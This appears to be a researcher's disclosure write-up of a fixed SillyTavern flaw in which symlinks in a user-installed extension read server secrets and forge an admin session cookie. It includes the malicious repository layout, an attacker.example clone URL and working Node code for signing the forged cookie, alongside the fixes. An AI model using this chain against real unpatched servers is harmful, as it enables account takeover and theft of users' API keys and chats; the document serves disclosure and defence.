---
title: "SillyTavern: symlinks in a user extension read server files and forge an admin session"
date: 2026-12-22T18:30:00+05:30
draft: false
disclosed: true
program: "SillyTavern"
vuln_class: "Symlink file read (CWE-59)"
severity: "High, 8.1"
status: "Fixed in 1.20.0 (credited)"
tags:
  - web
  - symlink
  - path-traversal
  - session-forgery
  - nodejs
  - ai-security
description: "How a git-installed extension with symbolic links bypassed SillyTavern's path check to read data/cookie-secret.txt and forge an admin cookie, the two staging-fixed bugs I dropped first, and how 1.20.0 closed it."
image: images/sillytavern-symlink-card.png
results_where: "SillyTavern 1.19.1, fixed in 1.20.0"
results:
  - {s: ok, k: "advisory", v: "GHSA-qh6h-wq93-533x (8.1)"}
  - {s: ok, k: "non-admin to admin cookie", v: "verified on 127.0.0.1"}
  - {s: ok, k: "git backends affected", v: "system git + isomorphic-git"}
  - {s: warn, k: "closed as", v: "duplicate, credited"}
  - {s: warn, k: "other 1.19.1 bugs dropped", v: "2, already on staging"}
---

![How a non-admin extension install crosses SillyTavern's path check, leaks cookie-secret.txt, and signs an admin session](/images/sillytavern-symlink-chain.png)

SillyTavern `1.20.0` shipped a fix for
[GHSA-qh6h-wq93-533x](https://github.com/SillyTavern/SillyTavern/security/advisories/GHSA-qh6h-wq93-533x)
(`CVSS 8.1`, High), a symbolic-link file read in user-installed extensions that reaches other users'
API keys and the server's session-signing secret. I found and reported it independently during an
audit of self-hosted AI tools; an earlier private report had reached the maintainers first, so mine
was closed as a duplicate with credit on the published advisory.

## TL;DR

- **Any logged-in user** in multi-user mode could install an extension into their own folder from an
  arbitrary `http:` or `https:` git URL (`POST /api/extensions/install` without `global: true`).
- **Both git backends preserved symbolic links:** system `git` and the built-in `isomorphic-git`
  fallback both wrote mode-`120000` entries to disk as real symlinks on Linux, macOS and Docker.
- **The file server checked path strings, not real targets:** `createExtensionsRouteHandler` checked
  `isPathUnderParent(directory, path.resolve(localPath))` without calling `fs.realpath`, then
  handed the path to `res.sendFile`, which followed the link.
- **Reading two files gave full admin:** `data/cookie-secret.txt` holds the `Keygrip` key for
  `cookie-session`, and `/etc/hostname` gives the `session-<sha256(hostname)[:8]>` cookie name.
  Signing `{ handle: "default-user", csrfToken }` forged an admin session with CSRF satisfied.
- **Fixed in `1.20.0`** ([`0ce63621`](https://github.com/SillyTavern/SillyTavern/commit/0ce636215fd0cb8048e016340acd4ef793c8fe10)
  and [`303f10e7`](https://github.com/SillyTavern/SillyTavern/commit/303f10e7a9a1c77fee849fe8706a50f9d9608f3d)).
  Multi-user operators with untrusted accounts still need to delete `data/cookie-secret.txt` and
  rotate stored API keys after updating.

## Mapping the surface, and the two bugs I dropped first

SillyTavern sits in front of language-model APIs and local inference servers, so its `data/` folder
holds everything an attacker wants from an AI deployment: provider API keys in each user's
`secrets.json`, prompt and chat histories, `config.yaml`, and the session secret.

I audited release `1.19.1` (`82b64a45`) on an isolated local instance bound to `127.0.0.1` with
canary accounts. Before testing anything, I set two filters so I wouldn't waste the maintainers'
time:

1. **Read every published GHSA and `SECURITY.md` first.** SillyTavern already had 15 published
   advisories and a clear rule on SSRF: endpoints meant to fetch user-supplied URLs are out of
   scope unless they bypass an enabled filter.
2. **Check `origin/staging` before writing a report.** At the time (`3 Dec 2026`), `staging`
   (`c96a1d0c`) sat 78 commits ahead of `1.19.1`.

Mapping every filesystem sink and multi-user route turned up three bugs that worked end-to-end on
`1.19.1`:

- **Group-chat `chats[]` traversal:** `/api/groups/create` and `/api/groups/edit` stored `chats[]`
  entries verbatim, and `/api/chats/search` and `/api/chats/recent` joined each ID straight into
  `${chatId}.jsonl`, letting one user read another user's chat files. Diffing against `staging`
  showed PR `#6239` (`04daeef0`) had already closed it. Dropped.
- **Loopback filter bypass on `/api/search/visit`:** `private-request-filter` treated `0.0.0.0`,
  `::` and IPv4-mapped IPv6 (`::ffff:127.0.0.1`) as public addresses. Also already fixed on
  `staging`. Dropped.
- **Symbolic links inside a third-party extension:** `git diff 1.19.1 origin/staging` on
  `src/users.js` and `src/endpoints/extensions.js` showed the extension serving route was
  unchanged.

Only the third survived the `staging` check, so that became the report.

## Installing a symlink without admin rights

In multi-user mode (`enableUserAccounts: true`), SillyTavern separates ordinary accounts from
administrators. Global extensions live in `public/scripts/extensions/third-party` and require an
admin, while per-user extensions live under `data/<handle>/extensions` and do not
(`src/endpoints/extensions.js:96-100`):

```javascript
router.post('/install', async (request, response) => {
    const { url, global, branch } = request.body;

    if (global && !request.user.profile.admin) {
        return response.status(403).send('Forbidden: No permission to install global extensions.');
    }
```

Any non-admin user can pass `"url": "https://attacker.example/ext.git"` with `global` omitted. The
handler sanitizes the repository basename, clones it into `data/<handle>/extensions/<name>`, and
checks that `manifest.json` parses as a JSON object.

Git tracks symbolic links as tree entries with mode `120000`. A repository needs only a minimal
`manifest.json`, an empty script, and links pointing wherever the attacker wants:

```text
manifest.json
i.js
leak_bob      -> ../../../bob/secrets.json
leak_cookie   -> ../../../cookie-secret.txt
leak_hostname -> /etc/hostname
```

Notice the relative paths. Because every user's extension lands at
`data/<handle>/extensions/<name>/`, three levels up (`../../../`) always reaches `data/`, even when
the attacker has no idea where SillyTavern is installed on disk.

SillyTavern also has a `git.backend` setting (`auto`, `system`, or `builtin`), where `builtin` uses
`isomorphic-git` instead of the `git` binary. I forced `git.backend: builtin` to see whether the
JavaScript implementation skipped symlinks. It didn't: `IsomorphicGitClient.clone`
(`src/git/client.js:118-128`) hands Node's real `node:fs` module to `isomorphic-git`, which calls
`fs.symlink` during checkout. Both backends wrote `lrwxrwxrwx` links on disk.

The same primitive works after install too. `POST /api/extensions/update` pulls new commits, and
`extensions.autoUpdate` is enabled by default, so an extension that looked clean at install time can
introduce a link later.

## The path check that only checked strings

Once installed, extension files are served from `/scripts/extensions/third-party/*` by
`createExtensionsRouteHandler` (`src/users.js:1092-1120`):

```javascript
function createExtensionsRouteHandler(directoryFn) {
    return async (req, res) => {
        const directory = directoryFn(req);
        const filePath = decodeURIComponent(req.params[0]);
        const localPath = path.join(directory, filePath);
        if (!isPathUnderParent(directory, path.resolve(localPath))) {
            return res.sendStatus(403);
        }
        if (fs.existsSync(localPath)) {
            return res.sendFile(filePath, { root: directory });
        }
```

And `isPathUnderParent` (`src/util.js:1405-1412`) compares normalized strings:

```javascript
export function isPathUnderParent(parentPath, childPath) {
    const normalizedParent = path.normalize(parentPath);
    const normalizedChild = path.normalize(childPath);
    const relativePath = path.relative(normalizedParent, normalizedChild);

    return relativePath !== '..'
        && !relativePath.startsWith('..' + path.sep)
        && !path.isAbsolute(relativePath);
}
```

`isPathUnderParent` is written properly for plain `../` traversal: there is no missing-separator
prefix bug, and requesting `/user/files/../../../../etc/passwd` directly returns `404`.

What it never asks is where the filesystem entry actually points. `path.join`, `path.resolve` and
`path.normalize` are pure string operations; none of them touches the disk. For
`data/mallory/extensions/ext/leak_cookie`, the resolved string is still under
`data/mallory/extensions`, so `isPathUnderParent` returns `true`. Then `res.sendFile` opens the
file through the operating system, follows the symlink to `data/cookie-secret.txt`, and sends its
contents back with `HTTP 200`.

## From file read to an admin session

Reading `../../../bob/secrets.json` already exposes another user's stored API keys, and reading
`config.yaml` exposes server settings and basic-auth credentials. Turning that file read into full
administrator access came down to four details in how SillyTavern signs and checks sessions:

1. **The signing key sits at `data/cookie-secret.txt`.** `src/server-main.js:156-162` configures
   `cookie-session` (`2.1.1`) with `secret: getCookieSecret(globalThis.DATA_ROOT)`. Unlike server-side
   session stores, `cookie-session` puts the entire session JSON inside the cookie as base64url and
   signs `cookieName=payload` with `Keygrip` (HMAC-SHA1). Anyone with the secret can mint sessions
   offline.
2. **The cookie name is derived from the hostname.** `getCookieSessionName()` (`src/users.js:612-617`)
   hashes `os.hostname()`:
   `session-<sha256(hostname)[:8]>`. A symlink to `/etc/hostname` gives the exact string on Linux
   and Docker (or the attacker can read their own `Set-Cookie` header at login).
3. **CSRF trusts the signed cookie.** `csrfSync` (`src/server-main.js:174`) reads
   `req.session.csrfToken` from the cookie payload and compares it with the `X-CSRF-Token` request
   header. Putting a self-chosen token into the forged JSON and sending the same value in
   `X-CSRF-Token` passes CSRF without an extra round-trip.
4. **Sessions without a `version` field were upgraded instead of rejected.** Since `1.18.0`, logins
   store an account version hash in `request.session.version`. In `1.19.1`, `setUserDataMiddleware`
   (`src/users.js:993-999`) still had an upgrade path for older cookies:

```javascript
if (Object.hasOwn(request.session, 'version')) {
    if (request.session.version !== getAccountVersion(user)) {
        return response.sendStatus(403);
    }
} else {
    // Old session without a version: upgrade in place
    request.session.version = getAccountVersion(user);
}
```

Leaving `version` out of the forged JSON hit the `else` branch, so I didn't even need to read
`data/default-user/user.json` to compute `getAccountVersion` first (though the same symlink bug
could have read that file too).

Signing an admin cookie for `default-user` took ten lines of Node with `keygrip`:

```javascript
const cookieName = 'session-' + crypto.createHash('sha256').update(hostname).digest('hex').slice(0, 8);
const keygrip = new Keygrip([cookieSecret]);

const csrfToken = crypto.randomBytes(32).toString('hex');
const payload = Buffer.from(JSON.stringify({ handle: 'default-user', csrfToken })).toString('base64url');
const sig = keygrip.sign(`${cookieName}=${payload}`);
// Send Cookie: `${cookieName}=${payload}; ${cookieName}.sig=${sig}` and X-CSRF-Token: csrfToken
```

On the local `127.0.0.1` test instance, calling the admin-only user-list endpoint
(`POST /api/users/get`, gated by `requireAdminMiddleware`) with `mallory`'s real cookie returned
`403`. Calling it with the forged `default-user` cookie returned `200` with every account on the
server, and forging a cookie for `bob` read his private chats through the normal chat API.

## How 1.20.0 fixed it

SillyTavern closed both the file-serving bug and the versionless-cookie shortcut on `17 Dec 2026`,
before releasing `1.20.0` on `20 Dec 2026`:

- **Realpath containment on extension files ([`0ce63621`](https://github.com/SillyTavern/SillyTavern/commit/0ce636215fd0cb8048e016340acd4ef793c8fe10), `#6369`):**
  adds `resolveFileInDirectory(directoryPath, relativePath)` in `src/util.js`, which runs
  `fs.realpathSync` on both the extension's root directory and the requested file and checks
  `isPathUnderParent(root, file)` on the resolved paths. Both `createExtensionsRouteHandler` and
  `getManifest` now go through it. A link that stays inside its own extension folder still works,
  and an extension folder symlinked in by the server operator still works, while any link pointing
  outside the extension resolves outside `root` and returns `404`.
- **Mandatory session version ([`303f10e7`](https://github.com/SillyTavern/SillyTavern/commit/303f10e7a9a1c77fee849fe8706a50f9d9608f3d), `#6371`):**
  merged 39 minutes later, removing the `else` upgrade branch in `setUserDataMiddleware` so every
  session must carry a matching `request.session.version`.
- **Server-side logout and timeout ([`37284d9c`](https://github.com/SillyTavern/SillyTavern/commit/37284d9cebf5a31f2a7705b0962c07d188b27ec8), `#6404`):**
  enforces `sessionTimeout` on the server and invalidates sessions on logout.

One operational detail matters as much as the code patch: **upgrading to `1.20.0` does not rotate
`data/cookie-secret.txt`.** If an untrusted user already read that file, they can read `user.json`
from the same leak, compute `version`, and keep signing cookies after the update. As
`GHSA-qh6h-wq93-533x` notes, operators of multi-user servers with untrusted accounts must stop the
server, delete `data/cookie-secret.txt` so a fresh secret is generated on startup, and replace any
API keys that were stored on the server.

## Duplicate, credit, and what I thought I missed

When maintainer `Wolfsblvt` replied on `17 Dec`, they confirmed the bug, explained that an earlier
report covered the same issue and its fix was merged into `staging`, and said everyone who reported
it would be credited on the advisory once `1.20.0` shipped.

My immediate reply in the thread was to apologise for missing the fix on `staging` when I filed.
Looking at the commit history afterwards, I hadn't missed it: `staging` was still unfixed when I
tested `c96a1d0c` on `3 Dec` and when I submitted on `9 Dec`. Commit `0ce63621` landed on
`staging` at `00:07 UTC` on `17 Dec`, the same day as the reply. Another researcher had simply
reported it privately ahead of me while the patch was being prepared.

One other difference worth noting is severity. My report scored `8.8`
(`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`), counting availability as High because a forged
admin can delete users and data. The published advisory scored `8.1` (`...C:H/I:H/A:N`), scoring
the direct confidentiality and integrity impact without availability. `8.1` is the fairer reading.

## What this didn't reach

- **No remote code execution in the default configuration:** `enableServerPlugins` is `false` by
  default. Without an operator enabling server plugins and restarting, I found no admin endpoint
  that writes executable server code.
- **Windows hosts are unaffected by default:** Git on Windows leaves `core.symlinks` off unless
  explicitly enabled with developer mode or elevated privileges.
- **Single-user installs have no cross-user boundary,** though a malicious third-party extension
  (or a clean extension that adds a symlink on a later auto-update) could still read host files
  outside `DATA_ROOT`, such as `~/.ssh/`, from its browser script.

## Timeline

- **3 Dec 2026:** Audited SillyTavern `1.19.1` (`82b64a45`) and `staging` (`c96a1d0c`) locally on
  `127.0.0.1`; dropped two `1.19.1` bugs already fixed on `staging` and verified the extension
  symlink file read and `Keygrip` admin session forgery.
- **9 Dec 2026:** Filed private report via GitHub Security Advisories.
- **15 Dec 2026:** Posted a brief follow-up check-in on the advisory thread.
- **17 Dec 2026:** Fixes `#6369` and `#6371` merged into `staging`; `Wolfsblvt` confirmed the
  report as a duplicate of an earlier private report and noted credit would be added on publication.
- **20 Dec 2026:** SillyTavern `1.20.0` released and
  [GHSA-qh6h-wq93-533x](https://github.com/SillyTavern/SillyTavern/security/advisories/GHSA-qh6h-wq93-533x)
  published with credit.
